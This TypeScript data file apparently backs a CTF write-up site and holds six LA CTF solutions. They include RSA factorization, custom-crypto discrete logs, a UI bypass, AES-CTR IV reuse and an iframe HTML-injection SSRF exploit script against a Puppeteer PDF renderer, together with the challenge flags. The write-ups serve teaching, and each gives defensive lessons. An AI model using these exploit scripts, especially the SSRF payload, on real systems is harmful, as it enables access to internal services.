export type EvidenceImage = {
  src: string;
  caption: string;
};

export type Writeup = {
  slug: string;
  title: string;
  event: string;
  category: string;
  points?: string;
  difficulty: "Easy" | "Medium" | "Hard";
  summary: string;
  tags: string[];
  pattern: string;
  heroImage?: string;
  evidenceImages?: EvidenceImage[];
  sections: {
    heading: string;
    body: string[];
    bullets?: string[];
    code?: string;
  }[];
  flag?: string;
};

export const writeups: Writeup[] = [
  {
    slug: "smol-cats-rsa-small-primes",
    title: "smol cats: RSA with Small Primes",
    event: "LA CTF 2026",
    category: "Cryptography",
    points: "195",
    difficulty: "Easy",
    pattern: "Weak RSA key generation / small-prime factorization",
    heroImage: "/writeup-assets/image1.png",
    summary:
      "A classic RSA factorization challenge where the modulus was intentionally too small, allowing the private key to be recovered quickly.",
    tags: ["RSA", "Factorization", "SageMath", "Crypto"],
    evidenceImages: [
      { src: "/writeup-assets/image1.png", caption: "Challenge card showing the small-prime RSA hint and nc endpoint." },
      { src: "/writeup-assets/image2.png", caption: "Terminal output after factoring n, recovering p and q, and sending the decrypted value." }
    ],
    sections: [
      {
        heading: "Challenge description",
        body: [
          "The service simulates a hungry cat that encrypted the number of treats it wants using RSA. The prompt says the cat used tiny primes, which is the entire weakness of the challenge.",
          "The server provides n, e = 65537, and c. The goal is to recover the plaintext integer m and send it back to the service to receive the flag."
        ]
      },
      {
        heading: "Vulnerability analysis",
        body: [
          "RSA security depends on the difficulty of factoring the modulus n into p and q. In a proper deployment, n would be at least 2048 bits. Here, n is only around 200 bits, so factorization is practical.",
          "Once p and q are known, the private exponent d can be recomputed and the ciphertext can be decrypted normally."
        ],
        bullets: [
          "Factor n to recover p and q.",
          "Compute phi(n) = (p - 1)(q - 1).",
          "Recover d = e^{-1} mod phi(n).",
          "Decrypt m = c^d mod n.",
          "Send m back to the challenge server."
        ]
      },
      {
        heading: "Solution strategy",
        body: [
          "I first tried a pure Python Pollard Rho script. It worked conceptually, but it was slower than necessary because Python still has overhead for repeated large-integer operations.",
          "SageMath was the cleaner route because its factor() function uses optimized number-theory libraries. For this modulus size, the solve is effectively instant."
        ]
      },
      {
        heading: "Solver script",
        body: [
          "The script connects to the service, parses n/e/c, factors n, computes the private key, decrypts the ciphertext, and submits the result."
        ],
        code: `from pwn import *

# 1. Connect to the challenge service
io = remote('chall.lac.tf', 31224)

# 2. Parse RSA parameters
io.recvuntil(b'n = ')
n = Integer(io.recvline().strip())
io.recvuntil(b'e = ')
e = Integer(io.recvline().strip())
io.recvuntil(b'c = ')
c = Integer(io.recvline().strip())

print(f"[*] n = {n}")

# 3. Factor n with SageMath
factors = factor(n)
p, q = factors[0][0], factors[1][0]
print(f"[+] p = {p}")
print(f"[+] q = {q}")

# 4. Rebuild the private key and decrypt
phi = (p - 1) * (q - 1)
d = inverse_mod(e, phi)
m = power_mod(c, d, n)

# 5. Submit answer
print(f"[*] m = {m}")
io.sendlineafter(b'want? ', str(m).encode())
io.interactive()`
      },
      {
        heading: "Takeaway",
        body: [
          "Large key size is not optional in RSA. If n is small enough to factor, the whole encryption scheme collapses immediately because the private key can be reconstructed."
        ]
      }
    ],
    flag: "lactf{sm0l_pr1m3s_4r3_n0t_s3cur3}"
  },
  {
    slug: "the-trial-ui-bypass",
    title: "The Trial: Bypassing Hostile UI",
    event: "LA CTF 2026",
    category: "Web Exploitation",
    points: "127",
    difficulty: "Easy",
    pattern: "Client-side obstacle bypass / direct backend request",
    heroImage: "/writeup-assets/image3.png",
    summary:
      "A web challenge where the browser UI was intentionally annoying, but the backend accepted a direct request with the correct parameter.",
    tags: ["Web", "Client-side", "API", "Console"],
    evidenceImages: [
      { src: "/writeup-assets/image3.png", caption: "Challenge card and public challenge URL." },
      { src: "/writeup-assets/image4.png", caption: "Source review showing the client-side submit logic." },
      { src: "/writeup-assets/image5.png", caption: "DevTools console payload used to send the request directly." },
      { src: "/writeup-assets/image6.png", caption: "Server response showing the flag returned by the backend." }
    ],
    sections: [
      {
        heading: "Challenge description",
        body: [
          "The page asks the user to complete the sentence: I want the ____.",
          "The UI is intentionally hostile: a spinning range slider makes precise selection painful, the submit button moves away from the cursor, and the lucky button redirects away from the challenge."
        ]
      },
      {
        heading: "Reconnaissance",
        body: [
          "The important part is not the animation. The useful evidence is inside the frontend JavaScript. The submit handler sends data to a backend endpoint, and the intended word is strongly implied by the challenge prompt: flag.",
          "Because all the difficulty is in the UI, the clean solve is to skip the UI and speak to the backend directly."
        ],
        bullets: [
          "Open DevTools and inspect the page source.",
          "Find the submit.addEventListener handler.",
          "Identify the /getflag endpoint and the expected payload.",
          "Send the correct word directly from the console."
        ]
      },
      {
        heading: "Console injection",
        body: [
          "The browser already has same-origin access to the backend, so a fetch call from DevTools is enough."
        ],
        code: `fetch('/getflag', {
  method: 'POST',
  headers: { 'Content-Type': 'application/json' },
  body: JSON.stringify({ word: 'flag' })
})
  .then(res => res.text())
  .then(console.log);`
      },
      {
        heading: "Result and lesson",
        body: [
          "The server returned the flag immediately. The lesson is that frontend friction is not a security boundary. If the backend accepts a simple parameter, users can send that parameter without interacting with the intended UI."
        ]
      }
    ],
    flag: "lactf{gregor_samsa_awoke_from_wait_thats_the_wrong_book}"
  },
  {
    slug: "invoice-generator-xss-to-ssrf",
    title: "Invoice Generator: XSS to SSRF via Server-side PDF Rendering",
    event: "LA CTF 2026",
    category: "Web Exploitation",
    points: "235",
    difficulty: "Medium",
    pattern: "Unsanitized HTML injection in server-side PDF renderer",
    heroImage: "/writeup-assets/image7.png",
    summary:
      "User input was injected into HTML rendered by Puppeteer, allowing an iframe to load an internal flag service into the generated PDF.",
    tags: ["Web", "XSS", "SSRF", "Puppeteer", "PDF"],
    evidenceImages: [
      { src: "/writeup-assets/image7.png", caption: "Challenge card for the invoice generator web task." },
      { src: "/writeup-assets/image8.png", caption: "Running instance and deployed invoice generator UI." },
      { src: "/writeup-assets/image9.png", caption: "Invoice form that accepts customer input." },
      { src: "/writeup-assets/image10.png", caption: "Extracted distribution showing the flag service and invoice generator files." },
      { src: "/writeup-assets/image11.png", caption: "Generated PDF rendering the internal flag content in the invoice." }
    ],
    sections: [
      {
        heading: "Challenge description",
        body: [
          "The application generates a downloadable invoice PDF from user-controlled form fields such as customer name, item, cost, and date.",
          "The objective is to retrieve a flag hosted on an internal service that is not directly reachable from the public internet."
        ]
      },
      {
        heading: "Reconnaissance and vulnerability",
        body: [
          "Source review shows that the backend uses Puppeteer, meaning a real headless browser renders the invoice HTML into a PDF.",
          "The name parameter is interpolated directly into the HTML template without sanitization. That makes the invoice renderer vulnerable to HTML injection. Because Puppeteer runs server-side inside the Docker network, injected HTML can force it to request internal services."
        ],
        bullets: [
          "PDF rendering: Puppeteer / Headless Chrome.",
          "Input sink: direct interpolation of the name field into HTML.",
          "Internal target: http://flag:8081/flag.",
          "Attack path: inject an iframe that loads the internal URL."
        ]
      },
      {
        heading: "Exploit script",
        body: [
          "The payload is placed in the name field. When the server generates the PDF, Puppeteer loads the internal flag service and embeds the response into the document."
        ],
        code: `import requests

TARGET_URL = "https://lactf-invoice-generator-fer2s.instancer.lac.tf/generate-invoice"

payload = '''<iframe
src="http://flag:8081/flag"
width="100%"
height="500px"
style="border:none;"></iframe>'''

invoice_data = {
    "name": payload,
    "item": "MSIB Pentest Service",
    "cost": "1337",
    "datePurchased": "2026-02-07"
}

print(f"[*] Attacking target: {TARGET_URL}")
response = requests.post(TARGET_URL, json=invoice_data)

if response.status_code == 200:
    with open("invoice_flag.pdf", "wb") as f:
        f.write(response.content)
    print("[+] SUCCESS: invoice_flag.pdf saved")
else:
    print(f"[-] Failed: {response.status_code}")
    print(response.text)`
      },
      {
        heading: "Result and lesson",
        body: [
          "Opening the generated PDF revealed the internal flag page inside the Bill To section. The main defensive lesson is to sanitize user input before rendering HTML and to isolate PDF renderers from internal services wherever possible."
        ]
      }
    ],
    flag: "lactf{plz_s4n1t1z3_y0ur_purch4s3_l1st}"
  },
  {
    slug: "the-clock-custom-crypto",
    title: "The Clock: Custom Crypto and Smooth Group Order",
    event: "LA CTF 2026",
    category: "Cryptography",
    difficulty: "Hard",
    pattern: "Hidden modulus recovery + smooth-order discrete logarithm",
    heroImage: "/writeup-assets/image12.png",
    summary:
      "A custom Diffie-Hellman-like group over circle points was broken by recovering the hidden modulus and solving a smooth-order discrete logarithm.",
    tags: ["Crypto", "DLP", "Pohlig-Hellman", "SageMath"],
    evidenceImages: [
      { src: "/writeup-assets/image12.png", caption: "Solver output recovering the modulus, solving the discrete logarithm, and printing the flag." }
    ],
    sections: [
      {
        heading: "Challenge overview",
        body: [
          "The challenge implements a custom Diffie-Hellman exchange over points satisfying x² + y² ≡ 1 mod p.",
          "Instead of giving p directly, the challenge redacts the modulus and provides public points, a base point, Bob's public key, Alice's public key, and an AES-encrypted flag."
        ]
      },
      {
        heading: "Recovering the hidden modulus",
        body: [
          "For every valid point, x² + y² - 1 must be divisible by p. Therefore, taking the GCD of that expression for two public points recovers the hidden modulus or a multiple of it."
        ],
        code: `val1 = base_raw[0]**2 + base_raw[1]**2 - 1
val2 = alice_raw[0]**2 + alice_raw[1]**2 - 1
p = gcd(val1, val2)

if not is_prime(p):
    p = list(factor(p))[-1][0]`
      },
      {
        heading: "Group structure",
        body: [
          "The custom addition rule is equivalent to complex multiplication if a point (x, y) is mapped to y + i·x in GF(p²). This turns the custom group problem into a more standard finite-field discrete logarithm problem.",
          "After recovering p, the group order is smooth enough that SageMath's discrete_log can solve the problem using Pohlig-Hellman."
        ],
        bullets: [
          "Set up GF(p²) with i² = -1.",
          "Map points using (x, y) -> y + i·x.",
          "Solve Alice's secret exponent with discrete_log.",
          "Compute the shared secret using Bob's public value.",
          "Derive the AES key and decrypt the flag."
        ]
      },
      {
        heading: "Core SageMath solver",
        body: [
          "The relevant part is the field mapping and discrete logarithm solve."
        ],
        code: `Fp = GF(p)
R.<x> = PolynomialRing(Fp)
K.<i> = GF(p^2, modulus=x^2 + 1)

def to_complex(P):
    return K(P[1]) + i*K(P[0])

base_val = to_complex(base_raw)
alice_pub_val = to_complex(alice_raw)
bob_pub_val = to_complex(bob_raw)

alice_secret = discrete_log(alice_pub_val, base_val)
shared = bob_pub_val^alice_secret`
      },
      {
        heading: "Takeaway",
        body: [
          "Custom cryptography is risky because the implementation can accidentally create structure that makes the hard problem easy. Here, the hidden modulus could be recovered and the group order was smooth enough for Pohlig-Hellman."
        ]
      }
    ],
    flag: "lactf{t1m3_c0m3s_f4r_u_4all}"
  },
  {
    slug: "six-seven-low-entropy-rsa",
    title: "Six Seven: Low-Entropy RSA Prime Generation",
    event: "LA CTF 2026",
    category: "Cryptography",
    points: "126",
    difficulty: "Medium",
    pattern: "RSA prime generation with only digits 6 and 7",
    heroImage: "/writeup-assets/image13.png",
    summary:
      "RSA primes were generated only from digits 6 and 7, making the modulus factorable with digit-by-digit tree search.",
    tags: ["RSA", "Low Entropy", "DFS", "PoW"],
    evidenceImages: [
      { src: "/writeup-assets/image13.png", caption: "Challenge card showing the six-seven RSA hint and nc endpoint." }
    ],
    sections: [
      {
        heading: "Challenge overview",
        body: [
          "The server provides an RSA modulus n and ciphertext c, but the source reveals that p and q are 256-digit decimal integers made only from the digits 6 and 7. Both primes end with 7.",
          "A proof-of-work step is required before receiving the challenge parameters."
        ]
      },
      {
        heading: "Vulnerability analysis",
        body: [
          "The modulus looks large, but the prime-generation entropy is extremely low. Since each decimal digit has only two possibilities, p and q can be rebuilt from right to left.",
          "At digit position k, the product p × q must match n modulo 10^k. This gives a strong pruning rule for a tree search."
        ],
        bullets: [
          "Start with p = 7 and q = 7 because both end with 7.",
          "For each next digit, try only four combinations: 66, 67, 76, 77.",
          "Keep only candidates where p_partial × q_partial ≡ n mod 10^k.",
          "At 256 digits, verify p × q = n and decrypt RSA normally."
        ]
      },
      {
        heading: "Factorization core",
        body: [
          "The DFS is fast because modular pruning removes almost all branches."
        ],
        code: `stack = [(7, 7, 1)]
p_found = q_found = None

while stack:
    curr_p, curr_q, pos = stack.pop()

    if pos == 256:
        if curr_p * curr_q == n:
            p_found, q_found = curr_p, curr_q
            break
        continue

    mod = 10 ** (pos + 1)
    target = n % mod

    for dp in [6, 7]:
        for dq in [6, 7]:
            next_p = dp * (10 ** pos) + curr_p
            next_q = dq * (10 ** pos) + curr_q
            if (next_p * next_q) % mod == target:
                stack.append((next_p, next_q, pos + 1))`
      },
      {
        heading: "Decryption",
        body: [
          "After recovering p and q, the rest is standard RSA: compute phi, derive d, decrypt c, and convert the integer message back to bytes."
        ],
        code: `phi = (p_found - 1) * (q_found - 1)
d = inverse(65537, phi)
m = pow(c, d, n)
print(long_to_bytes(m).decode())`
      },
      {
        heading: "Takeaway",
        body: [
          "A large modulus does not help if the primes are generated from a tiny search space. Randomness quality is part of cryptographic security, not an implementation detail."
        ]
      }
    ],
    flag: "lactf{wh4t_67s_15_blud_f4ct0r1ng_15_blud_31nst31n}"
  },
  {
    slug: "sisyphus-garbled-circuit-iv-reuse",
    title: "Sisyphus: Garbled Circuit IV Reuse",
    event: "LA CTF 2024",
    category: "Cryptography",
    points: "170",
    difficulty: "Hard",
    pattern: "Python default argument bug causing AES-CTR IV reuse",
    heroImage: "/writeup-assets/image14.png",
    summary:
      "A Python default-argument bug reused one AES-CTR IV across garbled circuit ciphers, allowing output labels to be recovered.",
    tags: ["Crypto", "AES-CTR", "Garbled Circuit", "Python"],
    evidenceImages: [
      { src: "/writeup-assets/image14.png", caption: "Challenge card for Sisyphus." },
      { src: "/writeup-assets/image15.png", caption: "Solver output showing recovered labels and final flag." }
    ],
    sections: [
      {
        heading: "Challenge overview",
        body: [
          "The server implements a garbled circuit using AES-CTR. It gives us input labels and encrypted table rows, then asks for the correct output label for a chosen input path.",
          "The target is to recover the correct label and submit it as proof that the circuit was evaluated correctly."
        ]
      },
      {
        heading: "Bug analysis",
        body: [
          "The core bug is a Python default argument in the Cipher class constructor: iv = get_random_bytes(8). Default arguments are evaluated once when the function is defined, not every time the function is called.",
          "As a result, every Cipher instance shares the same IV. AES-CTR requires nonce/IV uniqueness; reusing it across many encryptions breaks the security assumption. The server also leaks the IV, which completes the attack path."
        ],
        code: `class Cipher():
    # Bug: this default value is created once, then reused
    def __init__(self, idx, *labels, iv=get_random_bytes(8)):
        ivs[labels[0].ptr][labels[1].ptr] = iv
        # AES setup continues here...`
      },
      {
        heading: "Exploit strategy",
        body: [
          "Choosing input 0 gives labels for wire 0 and wire 1. With those labels and the leaked IV, the corresponding encrypted table row can be decrypted directly. Then the XOR relation between table rows is used to recover the target output label."
        ],
        bullets: [
          "Choose input 0 to receive known labels for the 0 path.",
          "Read the encrypted garbled table rows.",
          "Read the leaked global IV.",
          "Decrypt the row for the known input pointer pair.",
          "Use the XOR sum relation to derive the target label."
        ]
      },
      {
        heading: "Solver core",
        body: [
          "The important part is decrypting the known path and combining rows to calculate C1."
        ],
        code: `cipher_a0 = AES.new(key_a0, AES.MODE_CTR, nonce=iv)
cipher_b0 = AES.new(key_b0, AES.MODE_CTR, nonce=iv)

target_indices = (ptr_a0, ptr_b0)
if target_indices == (0, 0):
    ciphertext_c0 = bytes(16)
else:
    ciphertext_c0 = rows[target_indices]

c0 = cipher_a0.decrypt(cipher_b0.decrypt(ciphertext_c0))

# C1 = C0 ^ Row(0,1) ^ Row(1,0) ^ Row(1,1)
c1 = strxor(c0, rows[(0, 1)])
c1 = strxor(c1, rows[(1, 0)])
c1 = strxor(c1, rows[(1, 1)])

r.sendline(c1.hex().encode())`
      },
      {
        heading: "Takeaway",
        body: [
          "Small language-level mistakes can become cryptographic vulnerabilities. In Python, default values that call random generators should not be placed in function signatures when a new random value is needed for every call."
        ]
      }
    ],
    flag: "lactf{m4yb3_h3_w4s_h4ppy_aft3r_4all}"
  }
];

export function getWriteup(slug: string) {
  return writeups.find((writeup) => writeup.slug === slug);
}
